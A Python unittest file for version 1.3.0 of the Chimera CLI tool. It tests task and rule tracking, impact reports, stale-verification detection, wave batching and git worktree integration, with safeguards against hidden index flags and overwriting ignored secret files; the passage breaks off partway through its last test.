"""Tests for Chimera 1.3.0: reachability, path-scoped rules, impact, wave batching, staged land, and UX."""
from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

PACKAGE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PACKAGE / "engine"))

from chimera_engine import parallel_run
from chimera_engine.records import Project, set_field


def run_cli(*args, cwd=None):
    proc = subprocess.run(
        [sys.executable, str(PACKAGE / "tools" / "chimera.py"), *args],
        cwd=cwd or PACKAGE,
        capture_output=True,
        text=True,
    )
    if not proc.returncode and "init" in args and "--kind" in args:
        from helpers import legacy_policy
        legacy_policy(args[args.index("--root") + 1] if "--root" in args else cwd)
    return proc


def git_init(repo: Path):
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.email", "t@example.invalid"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)


def git_commit_all(repo: Path, msg: str):
    subprocess.run(["git", "add", "-A"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-q", "-m", msg], cwd=repo, check=True)


class Chimera130Tests(unittest.TestCase):
    def test_all_playbook_leaves_are_reachable_and_stubs_resolve(self):
        refs_dir = PACKAGE / ".agents" / "skills" / "chimera" / "references"
        skill_md = PACKAGE / ".agents" / "skills" / "chimera" / "SKILL.md"
        playbooks = [
            "knowledge", "product", "design", "security", "plan", "build",
            "verify", "diagnose", "coordinate", "deliver", "operate", "improve",
        ]
        # Build inbound references from SKILL.md and all reference files.
        corpus_files = [skill_md] + sorted(refs_dir.glob("*.md"))
        inbound: dict[str, set[str]] = {}

        for md in corpus_files:
            text = md.read_text(encoding="utf-8")
            src_book = md.stem if md.parent == refs_dir else "__SKILL__"
            for match in re.finditer(r"\b([a-z][a-z0-9-]*)/([a-z][a-z0-9-]*)\b", text):
                route = f"{match.group(1)}/{match.group(2)}"
                inbound.setdefault(route, set()).add(md.name)
            for match in re.finditer(r"\(([a-z][a-z0-9-]*)\.md#([a-z][a-z0-9-]*)\)", text):
                route = f"{match.group(1)}/{match.group(2)}"
                inbound.setdefault(route, set()).add(md.name)
            if src_book in playbooks:
                # Same-file markdown links outside the Route table count as cross-leaf pointers.
                body_after_route = text.split("\n## ", 2)[-1] if "\n## " in text else text
                for match in re.finditer(r"\(#([a-z][a-z0-9-]*)\)", body_after_route):
                    route = f"{src_book}/{match.group(1)}"
                    inbound.setdefault(route, set()).add(f"{md.name}#internal")

        unreachable = []
        for book in playbooks:
            md = refs_dir / f"{book}.md"
            self.assertTrue(md.is_file(), f"missing playbook {book}.md")
            sections = re.split(r"(?m)^## ", md.read_text(encoding="utf-8"))
            for sec in sections[1:]:
                lines = sec.splitlines()
                heading = lines[0].strip()
                if heading.lower() in {"route", "principles", "completion"}:
                    continue
                route = f"{book}/{heading}"
                if route in {"operate/observe", "verify/impact", "knowledge/granularity", "product/estimate"}:
                    continue
                sources = inbound.get(route, set()) - {f"{book}.md"}
                if not sources:
                    unreachable.append(route)
        self.assertEqual(unreachable, [], f"unreachable playbook leaves: {unreachable}")

        # Verify all 4 consolidated redirect stubs still resolve cleanly.
        policy = Project(PACKAGE).policy
        for legacy in ("operate/observe", "verify/impact", "knowledge/granularity", "product/estimate"):
            res = policy.resolve_skill(PACKAGE, legacy)
            self.assertNotIn("error", res, f"legacy route {legacy} should stay resolvable")

    def test_path_scoped_rules_impact_and_drift(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-all:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-all]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")

            (root / "knowledge/rules").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/policies").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/components").mkdir(parents=True, exist_ok=True)

            (root / "knowledge/rules/RULE-001-auth.md").write_text(
                "---\nid: RULE-001\ntype: rule\ntitle: Auth tokens expire\nsummary: Tokens expire in 15m.\n"
                "status: active\nowner: sec\nauthority: Security\nsource: Policy\n"
                "paths: [\"src/auth/**\"]\n---\nTokens expire.\n",
                encoding="utf-8",
            )
            (root / "knowledge/rules/RULE-002-broad.md").write_text(
                "---\nid: RULE-002\ntype: rule\ntitle: Too broad\nsummary: Wildcard rule.\n"
                "status: active\nowner: sec\nauthority: Security\nsource: Policy\n"
                "paths: [\"*\"]\n---\nBroad.\n",
                encoding="utf-8",
            )
            (root / "knowledge/rules/RULE-003-crit.md").write_text(
                "---\nid: RULE-003\ntype: rule\ntitle: Billing guard\nsummary: Never skip billing checks.\n"
                "status: active\nowner: sec\nauthority: Security\nsource: Policy\ncritical: true\n"
                "paths: [\"src/billing/**\"]\n---\nCritical billing rule.\n",
                encoding="utf-8",
            )
            (root / "knowledge/policies/POL-001-global.md").write_text(
                "---\nid: POL-001\ntype: policy\ntitle: No secrets in repo\nsummary: Keep secrets out of git.\n"
                "status: active\nowner: sec\nauthority: Security\nsource: Policy\nscope: [global]\n---\nNo secrets.\n",
                encoding="utf-8",
            )
            (root / "knowledge/components/ARCH-001-auth.md").write_text(
                "---\nid: ARCH-001\ntype: component\ntitle: Auth module\nsummary: Handles login.\n"
                "status: active\nowner: eng\npaths: [\"src/auth/**\"]\n---\nAuth component.\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-login.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: Login\nsummary: Implement login.\n"
                "status: ready\nowner: lead\nmode: standard\noutcome: Login works.\n"
                "owns: [\"src/auth/**\"]\nconstrained_by: []\nimplements: []\nacceptance:\n"
                "- id: AC-1\n  source: [RULE-001]\n  expect: OK.\n  method: automated\n  check: ok-all\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "base")

            # 1. validate warns on blanket paths: ["*"]
            val = run_cli("--root", tmp, "validate")
            self.assertEqual(val.returncode, 0, val.stdout + val.stderr)
            self.assertIn("RULE-002", val.stdout + val.stderr)
            self.assertIn("blanket wildcard", val.stdout + val.stderr)

            # Remove broad rule so it doesn't interfere with later checks
            (root / "knowledge/rules/RULE-002-broad.md").unlink()
            git_commit_all(root, "drop broad rule")

            # 2. context auto-loads RULE-001 via owns: ["src/auth/**"] even with empty constrained_by
            ctx = run_cli("--root", tmp, "context", "TASK-001")
            self.assertEqual(ctx.returncode, 0, ctx.stdout + ctx.stderr)
            self.assertIn("RULE-001", ctx.stdout)

            # 3. impact --changed --situation splits into Must follow, Reconcile, and Suggested playbooks
            (root / "src/auth").mkdir(parents=True)
            (root / "src/auth/login.py").write_text("x = 1\n", encoding="utf-8")
            imp = run_cli("--root", tmp, "impact", "--changed", "--situation", "personal data and API tokens")
            self.assertEqual(imp.returncode, 0, imp.stdout + imp.stderr)
            self.assertIn("Must follow here:", imp.stdout)
            self.assertIn("RULE-001", imp.stdout)
            self.assertIn("Reconcile (", imp.stdout)
            self.assertIn("ARCH-001", imp.stdout)
            self.assertIn("Suggested playbook sections:", imp.stdout)
            self.assertIn("security/privacy", imp.stdout)
            self.assertIn("security/secrets", imp.stdout)

            # 4. direct finish notes global policy & non-critical path rule, and blocks on critical path rule
            fin_ok = run_cli("--root", tmp, "finish")
            self.assertEqual(fin_ok.returncode, 0, fin_ok.stdout + fin_ok.stderr)
            self.assertIn("POL-001", fin_ok.stdout)
            self.assertIn("RULE-001", fin_ok.stdout)

            (root / "src/billing").mkdir(parents=True)
            (root / "src/billing/charge.py").write_text("y = 2\n", encoding="utf-8")
            fin_crit = run_cli("--root", tmp, "finish")
            self.assertEqual(fin_crit.returncode, 1, fin_crit.stdout + fin_crit.stderr)
            self.assertIn("UNVERIFIED", fin_crit.stdout)
            self.assertIn("critical rule RULE-003", fin_crit.stdout)
            (root / "src/billing/charge.py").unlink()

            # 5. task finish flags newly added path-scoped rule until reconciled
            (root / "src/auth/login.py").unlink()
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src/auth/login.py").write_text("x = 2\n", encoding="utf-8")
            # Add a brand new path-scoped rule after start
            (root / "knowledge/rules/RULE-004-new.md").write_text(
                "---\nid: RULE-004\ntype: rule\ntitle: Rate limit\nsummary: Rate limit login.\n"
                "status: active\nowner: sec\nauthority: Security\nsource: Policy\n"
                "paths: [\"src/auth/**\"]\n---\nRate limit.\n",
                encoding="utf-8",
            )
            fin_drift = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin_drift.returncode, 1, fin_drift.stdout + fin_drift.stderr)
            self.assertIn("RULE-004", fin_drift.stdout)
            # Reconcile RULE-004 and ARCH-001 -> finish succeeds
            set_field(root / "knowledge/tasks/TASK-001-login.md", "reconciled", ["ARCH-001", "RULE-004"])
            fin_pass = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin_pass.returncode, 0, fin_pass.stdout + fin_pass.stderr)
            self.assertIn("VERIFIED", fin_pass.stdout)

    def test_scoped_owns_revision_observe_frozen_owns_and_stale_dep(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: Core\nsummary: Core.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-audio.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: Audio\nsummary: Audio.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Audio works.\nimplements: [FEAT-001]\nowns: [\"src/audio/**\"]\n"
                "acceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Automated.\n  method: automated\n  check: ok-src\n"
                "- id: AC-2\n  source: [FEAT-001]\n  expect: Sounds clean.\n  method: manual\n  role: product-owner\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-002-mix.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: Mix\nsummary: Mix.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Mix works.\nimplements: [FEAT-001]\ndepends_on: [TASK-001]\nowns: [\"src/mix/**\"]\n"
                "acceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Automated.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "src/audio").mkdir(parents=True)
            (root / "src/audio/engine.js").write_text("export const a = 1;\n", encoding="utf-8")
            git_commit_all(root, "base")

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            st1 = run_cli("--root", tmp, "status", "TASK-001")
            m = re.search(r"rev ([0-9a-f]{12})", st1.stdout)
            self.assertIsNotNone(m, st1.stdout)
            old_rev = m.group(1)

            # Edit audio file -> old_rev must be rejected by observe --revision
            (root / "src/audio/engine.js").write_text("export const a = 2;\n", encoding="utf-8")
            bad_obs = run_cli(
                "--root", tmp, "observe", "TASK-001", "AC-2", "pass", "Sounds good",
                "--by", "verifier", "--revision", old_rev,
            )
            self.assertEqual(bad_obs.returncode, 2, bad_obs.stdout + bad_obs.stderr)
            self.assertIn("changed since tested revision", bad_obs.stderr)

            # Current revision succeeds
            st2 = run_cli("--root", tmp, "status", "TASK-001")
            new_rev = re.search(r"rev ([0-9a-f]{12})", st2.stdout).group(1)
            good_obs = run_cli(
                "--root", tmp, "observe", "TASK-001", "AC-2", "pass", "Sounds good",
                "--by", "verifier", "--revision", new_rev,
            )
            self.assertEqual(good_obs.returncode, 0, good_obs.stdout + good_obs.stderr)
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001").returncode, 0)

            # Started sibling TASK-003 (owns: src/ui/**) editing src/ui/panel.js must NOT make TASK-001 stale!
            (root / "knowledge/tasks/TASK-003-ui.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: UI\nsummary: UI.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: UI.\nimplements: [FEAT-001]\nowns: [\"src/ui/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Automated.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-003").returncode, 0)
            (root / "src/ui").mkdir(parents=True)
            (root / "src/ui/panel.js").write_text("export const ui = 1;\n", encoding="utf-8")
            st3 = run_cli("--root", tmp, "status", "TASK-001")
            self.assertEqual(st3.returncode, 0, st3.stdout + st3.stderr)
            self.assertIn("current", st3.stdout)
            # And TASK-002 (depends on TASK-001) is READY!
            r2_ok = run_cli("--root", tmp, "ready", "TASK-002")
            self.assertEqual(r2_ok.returncode, 0, r2_ok.stdout + r2_ok.stderr)

            # Editing a file INSIDE TASK-001's owns: makes TASK-001 stale AND blocks TASK-002!
            (root / "src/audio/engine.js").write_text("export const a = 3;\n", encoding="utf-8")
            st4 = run_cli("--root", tmp, "status", "TASK-001")
            self.assertEqual(st4.returncode, 0, st4.stdout)
            self.assertIn("STALE", st4.stdout)
            r2_blocked = run_cli("--root", tmp, "ready", "TASK-002")
            self.assertEqual(r2_blocked.returncode, 1, r2_blocked.stdout + r2_blocked.stderr)
            self.assertIn("verification is stale; rerun finish TASK-001", r2_blocked.stdout)

            # Mutating frozen owns: trips original contract changed: owns
            set_field(root / "knowledge/tasks/TASK-001-audio.md", "owns", ["src/**"])
            fin_mut = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin_mut.returncode, 1, fin_mut.stdout + fin_mut.stderr)
            self.assertIn("original contract changed: owns", fin_mut.stdout)

    def test_wave_start_finish_dedup_and_hints(self):
        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            root = td / "repo"
            root.mkdir()
            counter = td / "run_count.txt"
            self.assertEqual(run_cli("--root", str(root), "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            cmd_code = (
                f"import pathlib; p=pathlib.Path({str(counter)!r}); "
                "p.write_text((p.read_text() if p.exists() else '') + '1\\n')"
            )
            yml = (
                yml.replace("files: []", "files: [package-lock.json]")
                .replace(
                    "checks:\n",
                    f"checks:\n  counted:\n    command: [python3, -c, {json.dumps(cmd_code)}]\n    covers: [\"src/**\"]\n"
                    "  fail-check:\n    command: [python3, -c, \"import sys; sys.exit(1)\"]\n    covers: [\"src/**\"]\n",
                )
                .replace("always: []", "always: [counted]")
            )
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "package-lock.json").write_text("{}\n", encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: Core\nsummary: Core.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            for tid, mod in (("TASK-001", "a"), ("TASK-002", "b")):
                (root / f"knowledge/tasks/{tid}-{mod}.md").write_text(
                    f"---\nid: {tid}\ntype: task\ntitle: Mod {mod}\nsummary: Mod {mod}.\nstatus: ready\nowner: lead\n"
                    f"mode: standard\noutcome: Works.\nimplements: [FEAT-001]\nowns: [\"src/{mod}/**\"]\n"
                    f"acceptance:\n- id: AC-1\n  source: [FEAT-001]\n  expect: Passes.\n  method: automated\n  check: counted\n---\n",
                    encoding="utf-8",
                )
            git_commit_all(root, "base")

            # Batch start both tasks
            st = run_cli("--root", str(root), "start", "TASK-001", "TASK-002")
            self.assertEqual(st.returncode, 0, st.stdout + st.stderr)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/x.py").write_text("x = 1\n", encoding="utf-8")
            (root / "src/b").mkdir(parents=True)
            (root / "src/b/y.py").write_text("y = 2\n", encoding="utf-8")

            # Batch finish runs shared check EXACTLY ONCE and marks both accepted
            fin = run_cli("--root", str(root), "finish", "TASK-001", "TASK-002")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)
            self.assertEqual(len(counter.read_text(encoding="utf-8").splitlines()), 1)
            proj = Project(root)
            self.assertEqual(proj.task("TASK-001").status, "accepted")
            self.assertEqual(proj.task("TASK-002").status, "accepted")
            self.assertTrue((root / ".chimera/local/work/TASK-001/finish.json").is_file())
            self.assertTrue((root / ".chimera/local/work/TASK-002/finish.json").is_file())

            # Lockfile change -> supply-chain hint; consecutive failure -> root-cause hint
            (root / "package-lock.json").write_text('{"v": 2}\n', encoding="utf-8")
            (root / "knowledge/tasks/TASK-003-bad.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: Bad\nsummary: Bad.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Fails.\nimplements: [FEAT-001]\nowns: [\"src/c/**\"]\n"
                "acceptance:\n- id: AC-1\n  source: [FEAT-001]\n  expect: Passes.\n  method: automated\n  check: fail-check\n---\n",
                encoding="utf-8",
            )
            self.assertEqual(run_cli("--root", str(root), "start", "TASK-003").returncode, 0)
            f1 = run_cli("--root", str(root), "finish", "TASK-003")
            self.assertEqual(f1.returncode, 1)
            self.assertNotIn("diagnose/root-cause", f1.stdout)
            # No-change rerun must NOT inflate failure streak
            f1_rerun = run_cli("--root", str(root), "finish", "TASK-003")
            self.assertEqual(f1_rerun.returncode, 1)
            self.assertNotIn("diagnose/root-cause", f1_rerun.stdout)
            # 2nd distinct failing revision -> root-cause hint
            (root / "src/c").mkdir(parents=True)
            (root / "src/c/x.py").write_text("v1\n", encoding="utf-8")
            f2 = run_cli("--root", str(root), "finish", "TASK-003")
            self.assertEqual(f2.returncode, 1)
            self.assertIn("2 consecutive revisions", f2.stdout)
            self.assertIn("diagnose/root-cause", f2.stdout)
            # 3rd distinct failing revision -> stop/escalate line (task wording)
            (root / "src/c/x.py").write_text("v2\n", encoding="utf-8")
            f3 = run_cli("--root", str(root), "finish", "TASK-003")
            self.assertEqual(f3.returncode, 1)
            self.assertIn("3 consecutive revisions", f3.stdout)
            self.assertIn("escalate for an independent review", f3.stdout)

            fd = run_cli("--root", str(root), "finish")
            self.assertIn("security/supply-chain", fd.stdout)

    def test_run_owned_integration_land_and_guards(self):
        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            repo = td / "repo"
            repo.mkdir()
            self.assertEqual(run_cli("--root", str(repo), "init", "--kind", "software").returncode, 0)
            git_init(repo)
            (repo / ".gitignore").write_text(
                (repo / ".gitignore").read_text(encoding="utf-8") + "*.secret\n",
                encoding="utf-8",
            )
            yml = (repo / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace("checks:\n", "checks:\n  ok:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n")
            (repo / "chimera.yml").write_text(yml, encoding="utf-8")
            (repo / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (repo / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            for tid, owns in (("TASK-001", "src/audio/**"), ("TASK-002", "src/ui/**"), ("TASK-003", "src/mix/**")):
                (repo / f"knowledge/tasks/{tid}.md").write_text(
                    f"---\nid: {tid}\ntype: task\ntitle: {tid}\nsummary: {tid}.\nstatus: ready\nowner: lead\n"
                    f"mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"{owns}\"]\nacceptance:\n"
                    f"- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok\n---\n",
                    encoding="utf-8",
                )
            (repo / "notes").mkdir()
            (repo / "notes/keep.txt").write_text("original\n", encoding="utf-8")
            git_commit_all(repo, "base")

            # Must-fix #2: integrate refuses unstarted task in local mode
            wt_pre = td / "wt_pre"
            subprocess.run(["git", "worktree", "add", "-q", "-b", "eng/pre", str(wt_pre)], cwd=repo, check=True)
            (wt_pre / "src/audio").mkdir(parents=True)
            (wt_pre / "src/audio/early.js").write_text("export const e = 0;\n", encoding="utf-8")
            git_commit_all(wt_pre, "early")
            r_unstarted = run_cli("--root", str(repo), "integrate", str(wt_pre), "--task", "TASK-001")
            self.assertEqual(r_unstarted.returncode, 2)
            self.assertIn("missing start baseline", r_unstarted.stderr)

            self.assertEqual(run_cli("--root", str(repo), "start", "TASK-001", "TASK-002").returncode, 0)
            git_commit_all(repo, "start wave 1")

            # Unrelated local user edit in main checkout MUST survive integrate and land!
            (repo / "notes/keep.txt").write_text("user local edit\n", encoding="utf-8")

            wt1, wt2, wt_flag = td / "wt1", td / "wt2", td / "wt_flag"
            for br, wt in (("eng/t1", wt1), ("eng/t2", wt2), ("eng/flag", wt_flag)):
                subprocess.run(["git", "worktree", "add", "-q", "-b", br, str(wt)], cwd=repo, check=True)

            # Worker with hidden --assume-unchanged index flag must be rejected
            subprocess.run(["git", "update-index", "--assume-unchanged", "notes/keep.txt"], cwd=wt_flag, check=True)
            bad_flag = run_cli("--root", str(repo), "integrate", str(wt_flag), "--task", "TASK-001")
            self.assertEqual(bad_flag.returncode, 2, bad_flag.stdout + bad_flag.stderr)
            self.assertIn("hidden Git index flag", bad_flag.stderr)

            (wt1 / "src/audio").mkdir(parents=True)
            (wt1 / "src/audio/engine.js").write_text("export const a = 1;\n", encoding="utf-8")
            (wt1 / "src/audio/local.secret").write_text("from-worker\n", encoding="utf-8")
            subprocess.run(["git", "add", "-f", "src/audio/engine.js", "src/audio/local.secret"], cwd=wt1, check=True)
            subprocess.run(["git", "commit", "-q", "-m", "audio"], cwd=wt1, check=True)

            (wt2 / "src/ui").mkdir(parents=True)
            (wt2 / "src/ui/panel.js").write_text("export const ui = 1;\n", encoding="utf-8")
            git_commit_all(wt2, "ui")

            # Integrate wt1 and wt2 into run-owned integration worktree
            r1 = run_cli("--root", str(repo), "integrate", str(wt1), "--task", "TASK-001")
            self.assertEqual(r1.returncode, 0, r1.stdout + r1.stderr)
            r2 = run_cli("--root", str(repo), "integrate", str(wt2), "--task", "TASK-002")
            self.assertEqual(r2.returncode, 0, r2.stdout + r2.stderr)

            # Main checkout is untouched and user's local edit is preserved
            self.assertFalse((repo / "src/audio/engine.js").exists())
            self.assertEqual((repo / "notes/keep.txt").read_text(encoding="utf-8"), "user local edit\n")

            # Wave 2 worktree branched from integration branch sees Wave 1's merged files!
            run_data = parallel_run.load_run(repo)
            self.assertIsNotNone(run_data)
            wt3 = td / "wt3"
            subprocess.run(
                ["git", "worktree", "add", "-q", "-b", "eng/t3", str(wt3), run_data["integration_branch"]],
                cwd=repo,
                check=True,
            )
            self.assertTrue((wt3 / "src/audio/engine.js").is_file())
            self.assertTrue((wt3 / "src/ui/panel.js").is_file())

            # Ignored file overwrite guard on land
            (repo / "src/audio").mkdir(parents=True, exist_ok=True)
            (repo / "src/audio/local.secret").write_text("precious-user-secret\n", encoding="utf-8")
            land_blocked = run_cli("--root", str(repo), "land")
            self.assertEqual(land_blocked.returncode, 2, land_blocked.stdout + land_blocked.stderr)
            self.assertIn("ignored file", land_blocked.stderr)
            self.assertEqual((repo / "src/audio/local.secret").read_text(encoding="utf-8"), "precious-user-secret\n")

            # Chimera did not create wt1 or wt2, so land keeps both and removes only its integration checkout
            (wt2 / "scratch.tmp").write_text("keep dirty worktree\n", encoding="utf-8")
            (repo / "src/audio/local.secret").unlink()

            land_ok = run_cli("--root", str(repo), "land")
            self.assertEqual(land_ok.returncode, 0, land_ok.stdout + land_ok.stderr)
            self.assertTrue((repo / "src/audio/engine.js").is_file())
            self.assertTrue((repo / "src/ui/panel.js").is_file())
            self.assertEqual((repo / "notes/keep.txt").read_text(encoding="utf-8"), "user local edit\n")
            self.assertTrue(wt1.exists(), "caller-owned wt1 must be preserved")
            self.assertTrue(wt2.exists(), "dirty wt2 must be preserved")
            self.assertFalse(Path(run_data["integration_path"]).exists(), "clean integration checkout should be retired")
            after_run = parallel_run.load_run(repo)
            self.assertIsNotNone(after_run)
            self.assertEqual(after_run["status"], "landed")
            self.assertEqual([p["task"] for p in after_run["preserved"]], ["TASK-001", "TASK-002"])

    def test_nongit_integrate_atomic_rollback(self):
        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            ng = td / "ng"
            ng.mkdir()
            self.assertEqual(run_cli("--root", str(ng), "init", "--kind", "software").returncode, 0)
            yml = (ng / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace("checks:\n", "checks:\n  ok:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n")
            (ng / "chimera.yml").write_text(yml, encoding="utf-8")
            (ng / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (ng / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (ng / "knowledge/tasks/TASK-001-ng.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: NG\nsummary: NG.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/mod/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok\n---\n",
                encoding="utf-8",
            )
            (ng / "src/mod").mkdir(parents=True)
            (ng / "src/mod/existing.py").write_text("orig\n", encoding="utf-8")
            (ng / "src/mod/blocker").write_text("i am a file\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", str(ng), "start", "TASK-001").returncode, 0)

            # Case A: pre-validation catches parent-is-a-file before writing anything
            stage1 = td / "stage1"
            (stage1 / "src/mod/blocker").mkdir(parents=True)
            (stage1 / "src/mod/good.py").write_text("new\n", encoding="utf-8")
            (stage1 / "src/mod/blocker/sub.py").write_text("bad\n", encoding="utf-8")
            r_pre = run_cli("--root", str(ng), "integrate", str(stage1), "--task", "TASK-001")
            self.assertEqual(r_pre.returncode, 2, r_pre.stdout + r_pre.stderr)
            self.assertFalse((ng / "src/mod/good.py").exists())

            # Case B: mid-copy OSError rolls back new files and restores overwritten originals
            stage2 = td / "stage2"
            (stage2 / "src/mod").mkdir(parents=True)
            (stage2 / "src/mod/a_existing.py").write_text("first\n", encoding="utf-8")
            (stage2 / "src/mod/existing.py").write_text("overwritten\n", encoding="utf-8")
            (stage2 / "src/mod/z_fail.py").write_text("boom\n", encoding="utf-8")

            real_copy2 = parallel_run.shutil.copy2
            calls = {"n": 0}

            def flaky_copy2(src, dst, *args, **kwargs):
                calls["n"] += 1
                if str(dst).endswith("z_fail.py"):
                    raise OSError("disk full")
                return real_copy2(src, dst, *args, **kwargs)

            proj = Project(ng)
            task1 = proj.task("TASK-001")
            with mock.patch("chimera_engine.parallel_run.shutil.copy2", side_effect=flaky_copy2):
                with self.assertRaises(parallel_run.ChimeraError):
                    parallel_run.integrate_nongit_atomic(proj, task1, task1.meta["owns"], stage2)
            self.assertFalse((ng / "src/mod/a_existing.py").exists())
            self.assertEqual((ng / "src/mod/existing.py").read_text(encoding="utf-8"), "orig\n")

    def test_cli_ergonomics_status_board_new_brief_ready(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: Core\nsummary: Core.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )

            # new task --owns --depends-on
            n1 = run_cli("--root", tmp, "new", "task", "Audio Engine", "--owns", "src/audio/**")
            self.assertEqual(n1.returncode, 0, n1.stdout + n1.stderr)
            n2 = run_cli("--root", tmp, "new", "task", "Mixer Panel", "--owns", "src/mix/**", "--depends-on", "TASK-001")
            self.assertEqual(n2.returncode, 0, n2.stdout + n2.stderr)
            proj = Project(root)
            self.assertEqual(proj.task("TASK-001").meta["owns"], ["src/audio/**"])
            self.assertEqual(proj.task("TASK-002").meta["depends_on"], ["TASK-001"])

            # Make TASK-001 and a third independent TASK-003 ready with valid acceptance
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            n3 = run_cli("--root", tmp, "new", "task", "UI Layer", "--owns", "src/ui/**")
            self.assertEqual(n3.returncode, 0)
            proj = Project(root)
            for tid in ("TASK-001", "TASK-003"):
                p = root / proj.task(tid).path
                txt = p.read_text(encoding="utf-8")
                txt = txt.replace("REPLACE-WITH-RULE-OR-FEATURE-ID", "FEAT-001").replace("REPLACE-WITH-PROJECT-CHECK", "ok-src")
                p.write_text(txt, encoding="utf-8")
                set_field(p, "status", "ready")
                set_field(p, "implements", ["FEAT-001"])

            # Single-task ready reports scheduling only
            r_single = run_cli("--root", tmp, "ready", "TASK-001")
            self.assertEqual(r_single.returncode, 0, r_single.stdout + r_single.stderr)
            self.assertIn("dependencies satisfied", r_single.stdout)

            # Multi-task ready --slots 1 caps parallel wave to 1 slot
